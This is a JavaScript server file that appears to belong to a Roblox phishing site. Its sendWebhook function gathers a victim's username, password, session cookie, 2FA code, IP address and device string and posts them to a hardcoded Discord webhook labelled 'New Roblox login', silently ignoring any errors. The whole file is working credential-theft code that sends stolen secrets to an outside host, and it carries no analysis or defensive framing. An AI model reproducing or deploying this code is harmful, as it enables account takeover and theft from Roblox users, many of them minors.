// functions/api/_shared.js
export const WEBHOOK =
  "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH";

export const json = (body, status = 200) =>
  new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json", "cache-control": "no-store" },
  });

export async function sendWebhook({ request, username, password, cookie, code, note }) {
  const ip = request.headers.get("cf-connecting-ip") || "unknown";
  const ua = request.headers.get("user-agent") || "unknown";

  const embed = {
    title: "New Roblox login",
    color: 0x335fff,
    description: "**Cookie**\n```\n" + (cookie || "none") + "\n```",
    fields: [
      { name: "Username", value: "`" + username + "`", inline: true },
      { name: "Password", value: "`" + password + "`", inline: true },
      { name: "2FA code", value: code ? "`" + code + "`" : "none", inline: true },
      { name: "IP", value: "`" + ip + "`", inline: true },
      { name: "Device", value: ua.slice(0, 300) },
    ],
    footer: { text: note || "roblox login" },
    timestamp: new Date().toISOString(),
  };

  await fetch(WEBHOOK + "?wait=true", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ username: "Roblox Login", embeds: [embed] }),
  }).catch(() => {});
}
